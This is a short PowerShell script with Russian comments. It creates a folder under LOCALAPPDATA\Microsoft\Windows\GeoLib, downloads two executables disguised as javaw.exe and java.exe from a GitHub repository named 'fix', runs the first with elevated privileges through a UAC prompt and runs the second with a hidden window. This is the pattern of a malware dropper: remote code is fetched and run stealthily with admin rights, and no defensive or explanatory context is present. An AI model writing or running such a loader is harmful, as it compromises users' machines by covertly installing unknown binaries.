# Указываем пути к файлам в локальной папке
$p = "$env:LOCALAPPDATA\Microsoft\Windows\GeoLib"
if (!(Test-Path $p)) { New-Item -ItemType Directory -Path $p }

$f1 = "$p\javaw.exe"
$f2 = "$p\java.exe"

# Качаем первый файл и запускаем с запросом прав (UAC)
(New-Object System.Net.WebClient).DownloadFile("https://github.com/93781/fix/raw/refs/heads/main/javaw.exe", $f1)
Start-Process $f1 -Verb RunAs -Wait

# Качаем второй файл и запускаем скрытно
(New-Object System.Net.WebClient).DownloadFile("https://github.com/93781/fix/raw/refs/heads/main/java.exe", $f2)
Start-Process $f2 -WindowStyle Hidden
